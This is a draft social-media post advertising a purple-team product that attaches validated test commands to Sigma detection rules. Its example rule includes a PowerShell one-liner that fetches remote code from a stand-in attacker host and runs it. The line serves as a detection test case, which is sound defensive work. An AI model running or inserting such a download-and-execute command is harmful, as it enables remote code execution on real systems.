# Threads Post 4: IF_YOU_KNOW_THIS (9.6x Reach)
**Format:** `If You [Situation], [Know This]`
**Character Count:** ~500
**Hashtags:** #DetectionEngineering #Sigma #SIEM #PurpleTeam #Vorsyghta

---

## Post

**If you manage a SIEM, your detection rules have no test cases.**

You have 500 Sigma rules. How many have a `test_command` field that actually executes the TTP?

Vorsyghta's Purple Team: Red executes T1566.001 → Blue alerts → Sigma generated with *exact command line* as test case.

Every rule carries: technique_id, tactic, FP_estimate, test_command.

Rules that work in *your* environment. Not theoretical.

#DetectionEngineering #Sigma #SIEM #PurpleTeam #Vorsyghta

---

## Visual Suggestion
Rule comparison:
```
TYPICAL SIGMA RULE:
title: "Suspicious PowerShell"
technique_id: T1059.001
# No test_command field
# No FP_estimate
# No validation

VORSYGHTA-GENERATED RULE:
title: "T1566.001 - Phishing via PowerShell"
technique_id: T1566.001
tactic: initial_access
test_command: pwsh -c "IEX (iwr evil.com)"
FP_estimate: <5%
validation: "Executed in exercise EX-2024-001, detected by Splunk"
```

---

## Engagement
- **Poll:** "What % of your Sigma rules have test_command? 0% / <25% / 25-50% / >50%"
- **Reply:** "Tag your detection engineering lead"